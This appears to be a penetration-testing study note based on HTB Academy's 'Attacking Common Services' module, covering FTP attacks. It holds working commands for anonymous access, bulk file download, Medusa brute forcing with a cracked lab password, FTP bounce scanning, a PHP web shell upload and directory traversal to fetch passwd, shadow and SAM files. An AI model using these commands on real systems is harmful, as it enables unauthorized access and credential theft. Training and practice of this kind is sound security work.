---
tags:
  - cpts
  - ftp
  - brute-force
  - misconfiguration
  - network-attacks
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🔓 FTP (File Transfer Protocol) Attacks

> [!ABSTRACT] Overview
> This document covers **exploitation techniques** against FTP services, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. Unlike enumeration, these techniques aim to **gain unauthorized access, escalate privileges, or exploit misconfigurations**.
> 
> > *"The File Transfer Protocol (FTP) is a standard network protocol used to transfer files between computers. We can abuse misconfigurations or excessive privileges, exploit known vulnerabilities or discover new vulnerabilities."*

---

## 🏗️ FTP Attack Methodology

> [!INFO] Attack Chain & Objectives
> **Attack Chain Overview:**
> ```text
> Service Discovery → Misconfiguration Analysis → Authentication Attacks → File System Exploitation → Privilege Escalation
> ```
> 
> **Key Attack Objectives:**
> - **Unauthorized file access** through anonymous authentication.
> - **Credential compromise** via brute force attacks.
> - **Network pivoting** using FTP bounce attacks.
> - **Remote code execution** through file upload capabilities.
> - **Information disclosure** via configuration analysis.

---

## ⚠️ Misconfiguration Exploitation

> [!ATTENTION] Anonymous Access Abuse
> **Anonymous Authentication Attack:**
> ```bash
> # Test anonymous access
> ftp target_ip
> # Username: anonymous
> # Password: anonymous (or any email address)
> ```
> 
> **HTB Academy example session:**
> ```text
> $ ftp 192.168.2.142
> Connected to 192.168.2.142.
> 220 (vsFTPd 2.3.4)
> Name (192.168.2.142:user): anonymous
> 331 Please specify the password.
> Password: anonymous
> 230 Login successful.
> Remote system type is UNIX.
> Using binary mode to transfer files.
> ftp>
> ```

> [!EXAMPLE] Mass Data Extraction
> ```bash
> # Automated download of accessible files
> wget -m --no-passive ftp://anonymous:anonymous@target_ip
> 
> # Results in organized directory structure
> tree target_ip/
> └── target_ip
>     ├── sensitive_documents/
>     │   ├── passwords.txt
>     │   ├── database_config.ini
>     │   └── employee_list.xlsx
>     └── backup_files/
>         └── system_backup.tar.gz
> ```

---

## 🔐 Authentication Attacks

> [!EXAMPLE] Brute Force with Medusa
> **Basic Medusa Usage:**
> ```bash
> # Single user brute force
> medusa -u admin -P /usr/share/wordlists/rockyou.txt -h target_ip -M ftp
> 
> # HTB Academy example:
> medusa -u fiona -P /usr/share/wordlists/rockyou.txt -h 10.129.203.7 -M ftp
> ```
> 
> **Expected output:**
> ```text
> Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
> ACCOUNT CHECK: [ftp] Host: 10.129.203.7 (1 of 1, 0 complete) User: fiona (1 of 1, 0 complete) Password: 123456 (1 of 14344392 complete)
> ACCOUNT FOUND: [ftp] Host: 10.129.203.7 User: fiona Password: family [SUCCESS]
> ```

> [!EXAMPLE] Advanced Medusa Attacks
> ```bash
> # Multi-user brute force
> medusa -U userlist.txt -P passwords.txt -h target_ip -M ftp
> 
> # Targeted attack with common passwords
> medusa -u admin -p admin,password,123456,ftp,root -h target_ip -M ftp
> 
> # Slow brute force to avoid detection
> medusa -u admin -P passwords.txt -h target_ip -M ftp -t 1 -s 5
> ```

---

## 🌐 FTP Bounce Attack Exploitation

> [!INFO] Understanding the FTP Bounce Attack
> The FTP bounce attack exploits the `PORT` command to force the FTP server to initiate a connection to an arbitrary IP and port. This effectively turns the FTP server into a proxy for port scanning internal networks or bypassing firewall restrictions.

> [!EXAMPLE] Nmap FTP Bounce Scan
> ```bash
> # Nmap FTP bounce scan (-b flag)
> nmap -Pn -v -n -p80 -b anonymous:password@10.10.110.213 172.17.0.2
> ```
> 
> **Expected output:**
> ```text
> Starting Nmap 7.80 ( https://nmap.org ) at 2020-10-27 04:55 EDT
> Resolved FTP bounce attack proxy to 10.10.110.213 (10.10.110.213).
> Attempting connection to ftp://anonymous:password@10.10.110.213:21
> Connected:220 (vsFTPd 3.0.3)
> Login credentials accepted by FTP server!
> Initiating Bounce Scan at 04:55
> Completed Bounce Scan at 04:55, 0.54s elapsed (1 total ports)
> Nmap scan report for 172.17.0.2
> Host is up.
> 
> PORT   STATE  SERVICE
> 80/tcp open http
> ```

> [!EXAMPLE] Manual FTP Bounce Attack
> ```bash
> # Connect to FTP server
> ftp vulnerable_ftp_server
> 
> # Use PORT command to target internal host (Format: h1,h2,h3,h4,p1,p2)
> # Target 192.168.1.100:22 -> p1=0, p2=22 (0*256 + 22 = 22)
> ftp> port 192,168,1,100,0,22
> 200 PORT command successful.
> 
> # Trigger connection with LIST
> ftp> list
> 150 Here comes the directory listing.
> # Connection attempt made to target (Check response for open/closed port)
> ```

---

## 🗃️ File System Exploitation

> [!ATTENTION] Web Shell Upload Attack
> If the FTP server has write access to a web-accessible directory (e.g., `/var/www/html` or `htdocs`), you can upload a web shell for Remote Code Execution (RCE).
> ```bash
> # Create PHP web shell
> echo '<?php system($_GET["cmd"]); ?>' > shell.php
> 
> # Upload to web-accessible directory
> ftp> cd /var/www/html
> ftp> put shell.php
> ftp> quit
> 
> # Execute commands via browser or curl
> curl "http://target_ip/shell.php?cmd=whoami"
> ```

> [!EXAMPLE] Directory Traversal Attacks
> If the FTP server is misconfigured or vulnerable, you might be able to traverse directories to read sensitive files outside the FTP root.
> ```bash
> # Test directory traversal
> ftp> cd ../../../etc
> ftp> get passwd
> ftp> get shadow
> 
> # Windows traversal
> ftp> cd ..\..\..\Windows\System32
> ftp> get SAM
> ```

---

## 📋 FTP Attack Checklist

> [!TODO] Comprehensive Testing Checklist
> **Authentication Attacks:**
> - [ ] **Anonymous authentication:** Default access testing.
> - [ ] **Brute force with Medusa:** Automated password attacks.
> - [ ] **Password spraying:** Single password, multiple users.
> - [ ] **Default credentials:** Common username/password combinations.
> 
> **Exploitation Attacks:**
> - [ ] **FTP bounce scanning:** Internal network reconnaissance.
> - [ ] **File upload testing:** Web shell and malware upload.
> - [ ] **Directory traversal:** File system exploration.
> - [ ] **Configuration exploitation:** Modify server settings.
> 
> **Post-Exploitation:**
> - [ ] **Sensitive file extraction:** Configuration, credential files.
> - [ ] **Persistence mechanisms:** SSH keys, cron jobs, web shells.
> - [ ] **Privilege escalation:** SUID binaries, configuration abuse.
> - [ ] **Lateral movement:** Use FTP server as pivot point.

---

## 🎯 HTB Academy Lab Scenarios

> [!SUCCESS] Scenario 1: Anonymous Access Exploitation
> **Context:** Target has anonymous FTP with write access to web directory.
> **Action:** Upload web shell to `htdocs` and achieve RCE via `curl "http://target_ip/shell.php?cmd=whoami"`.

> [!SUCCESS] Scenario 2: Brute Force with Medusa
> **Context:** Discovered username through enumeration: `fiona`.
> **Action:** Run `medusa -u fiona -P /usr/share/wordlists/rockyou.txt -h target_ip -M ftp`. 
> **Result:** `fiona:family`. Access FTP and extract sensitive files.

> [!SUCCESS] Scenario 3: FTP Bounce Attack
> **Context:** Need to scan internal network from external position.
> **Action:** Use FTP server to scan internal network: `nmap -Pn -v -n -p80 -b anonymous:password@ftp_server internal_target`. Discover internal services through FTP proxy.

---

## 💡 Key Attack Insights

> [!TLDR] Summary & Common Patterns
> **Attack Effectiveness Factors:**
> 1. **Anonymous access:** Immediate exploitation opportunity.
> 2. **Write permissions:** Enable file upload attacks (Web Shells).
> 3. **Web directory access:** Direct path to code execution.
> 4. **Weak credentials:** Entry point for authorized access.
> 5. **Internal network position:** Pivot for lateral movement via Bounce Attacks.
> 
> **Common Attack Patterns:**
> 6. **Reconnaissance** → Anonymous testing → File extraction.
> 7. **Brute force** → Credential discovery → Privilege abuse.
> 8. **Bounce attack** → Internal scanning → Lateral movement.
> 9. **File upload** → Web shell → Remote code execution.
> 10. **Configuration abuse** → Persistence → Privilege escalation.
> 
> *This document provides comprehensive FTP attack methodologies based on HTB Academy's "Attacking Common Services" module, focusing on practical exploitation techniques for penetration testing and security assessment.*